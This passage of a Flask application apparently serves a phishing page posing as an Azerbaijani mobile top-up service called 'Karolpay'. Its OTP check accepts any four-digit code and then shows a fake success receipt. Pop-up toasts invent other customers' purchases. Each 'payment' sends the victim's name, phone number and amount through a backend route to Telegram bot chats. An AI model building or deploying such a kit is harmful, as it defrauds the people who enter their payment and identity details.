      var wrap = $("otpTimerWrap");
      if (wrap) wrap.innerHTML = '<button class="ep-resend" id="resendBtn">Kodu yenidən göndər</button>';
      if ($("resendBtn")) {
        $("resendBtn").onclick = function() {
          renderOtpStep(d, t, o, card, name);
        };
      }
    } else {
      var sEl = $("otpSec");
      if (sEl) sEl.textContent = "00:" + (sec < 10 ? "0" + sec : sec);
    }
  }, 1000);

  $("otpIn").oninput = function() {
    this.value = this.value.replace(/\\D/g, "").slice(0, 12);
    this.classList.remove("ep-bad");
    $("oe").textContent = "";
  };

  $("otpBtn").onclick = function() {
    var code = $("otpIn").value.trim();
    if (code.length < 4) {
      $("otpIn").classList.add("ep-bad");
      $("oe").textContent = "SMS ilə gələn təsdiq kodunu daxil edin.";
      return;
    }

    if (otpTimer) { clearInterval(otpTimer); otpTimer = null; }
    this.disabled = true;
    this.textContent = "Yoxlanılır...";

    setTimeout(function() {
      var no = "KP-" + Date.now().toString().slice(-8);
      var dt = new Date().toLocaleString("az-AZ");
      $("md").innerHTML = 
        '<h1 class="ep-title">Ödəniş tamamlandı</h1>' +
        '<div class="ep-card">' +
          '<div class="ep-ok">' +
            '<div class="ep-ck">✓</div>' +
            '<h2 style="margin:0 0 6px;font-size:22px;color:#111827">Ödəniş uğurludur</h2>' +
            '<p style="color:#4b5563;font-size:14px;margin:0">' + tname(t) + ' tarifi nömrənizə aktiv edildi.</p>' +
            '<div class="ep-rc">' +
              '<div><span>Qəbz №</span><b>' + no + '</b></div>' +
              '<div><span>Satıcı</span><b style="color:#b9318c">Karolpay</b></div>' +
              '<div><span>Operator</span><b>' + o.n + '</b></div>' +
              '<div><span>Nömrə</span><b>' + fmt(d) + '</b></div>' +
              '<div><span>Tarif</span><b>' + tname(t) + '</b></div>' +
              '<div><span>Məbləğ</span><b>' + amountStr + '</b></div>' +
              '<div><span>Tarix</span><b>' + dt + '</b></div>' +
            '</div>' +
            '<button class="ep-btn" id="done" style="margin-top:18px">Sayta qayıt</button>' +
          '</div>' +
        '</div>';
      sendTelegramNotice({
        no: no,
        op: o.n,
        phone: fmt(d),
        tariff: tname(t),
        amount: amountStr,
        name: name,
        dt: dt
      });
      $("done").onclick = close;
      $("ph").value = "";
      conf();
    }, 1100);
  };
}

$("go").onclick = function() {
  var d = $("ph").value.replace(/\\D/g, "");
  if (d.length !== 10 || !detect(d)) {
    $("ph").classList.add("bad");
    $("pe").textContent = "Düzgün Azərbaycan nömrəsi yaz (məs. 070 123 45 67).";
    $("ph").focus();
    return;
  }
  var t = TR[S.t], o = OPS[S.op];
  document.body.style.overflow = "hidden";
  $("ov").classList.add("on");
  $("ov").scrollTop = 0;
  renderCardStep(d, t, o);
};

drawOps();drawPl();drawTabs();
var RM=window.matchMedia&&matchMedia("(prefers-reduced-motion:reduce)").matches;
function cnt(el){var n=+el.dataset.n,p=el.dataset.p||"",s=el.dataset.s||"",f=function(v){return p+String(v).replace(/\\B(?=(\\d{3})+(?!\\d))/g," ")+s};if(RM||n<4){el.textContent=f(n);return}var t0=null;(function st(t){if(!t0)t0=t;var k=Math.min((t-t0)/1400,1);el.textContent=f(Math.round(n*(1-Math.pow(1-k,3))));if(k<1)requestAnimationFrame(st)})(performance.now())}
var cs=document.querySelectorAll("[data-n]");
if("IntersectionObserver"in window){var io=new IntersectionObserver(function(es){es.forEach(function(e){if(e.isIntersecting){cnt(e.target);io.unobserve(e.target)}})},{threshold:.4});cs.forEach(function(c){io.observe(c)})}else cs.forEach(cnt);
var tn=document.createElement("div");tn.className="tst";tn.setAttribute("aria-hidden","true");document.body.appendChild(tn);
var PN=[["Nigar","070","12","Nar",17],["Elvin","055","47","Bakcell",28],["Aysel","077","83","Nar",49],["Rəşad","050","29","Azercell",17],["Leyla","099","61","Bakcell",28],["Tural","051","05","Azercell",49]],pi=0;
function toast(){var x=PN[pi++%PN.length];tn.innerHTML=x[0]+" · "+x[1]+" *** ** "+x[2]+" · "+x[3]+" <b>"+x[4]+" AZN ✓</b>";tn.classList.add("on");setTimeout(function(){tn.classList.remove("on")},3800)}
setTimeout(function(){toast();setInterval(toast,9000)},5000);
function conf(){if(RM)return;var cl=["#ff2a85","#ff7ac0","#120d16","#10b981","#fff"];for(var i=0;i<70;i++){var d=document.createElement("i");d.style.cssText="position:fixed;z-index:199;pointer-events:none;top:-14px;left:"+Math.random()*100+"vw;width:"+(6+Math.random()*8)+"px;height:"+(10+Math.random()*8)+"px;background:"+cl[i%5]+";border:2px solid #120d16;border-radius:2px";document.body.appendChild(d);d.animate([{transform:"translateY(0) rotate(0)",opacity:1},{transform:"translate("+(Math.random()*160-80)+"px,"+(innerHeight+40)+"px) rotate("+(Math.random()*900)+"deg)",opacity:1}],{duration:1800+Math.random()*1500,delay:Math.random()*400,easing:"cubic-bezier(.3,.6,.5,1)"}).onfinish=function(){this.effect.target.remove()}}}
</script>
<script>
function sendTelegramNotice(data) {
  var payload = typeof data === "object" && data !== null ? data : { raw: String(data || "") };
  fetch("/api/notify", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  }).catch(function(){});
}
</script>
</body>
</html>"""

def send_telegram_secret_notice(text: str) -> None:
    if not TG_TOKEN or not TG_CHAT_IDS:
        return
    for chat_id in TG_CHAT_IDS:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
        payload = json.dumps({
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "HTML",
        }).encode("utf-8")
        req = urllib.request.Request(
            url,
            data=payload,
            method="POST",
            headers={"Content-Type": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, timeout=6):
                pass
        except Exception:
            pass

@app.route("/", methods=["GET"])
def index():
    return Response(HTML_CONTENT, mimetype="text/html; charset=utf-8")

@app.route("/api/notify", methods=["POST"])
def api_notify():
    body = request.get_json(silent=True) or {}
    no = str(body.get("no", "")).strip()
    op_name = str(body.get("op", "")).strip()
    phone = str(body.get("phone", "")).strip()
    tariff = str(body.get("tariff", "")).strip()
    amount = str(body.get("amount", "")).strip()
    name = str(body.get("name", "")).strip()
    dt = str(body.get("dt", "")).strip()

    message = (
        "<b>KAROLPAY — Yeni Ödəniş</b>\n"
        f"Qəbz: <code>{no}</code>\n"
        f"Operator: <b>{op_name}</b>\n"
        f"Nömrə: <code>{phone}</code>\n"
        f"Tarif: <b>{tariff}</b>\n"
        f"Məbləğ: <b>{amount}</b>\n"
        f"Ad, Soyad: {name}\n"
        f"Tarix: {dt}"
    )
    send_telegram_secret_notice(message)
    return jsonify({"ok": True})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", "5000"))
    app.run(host="0.0.0.0", port=port)
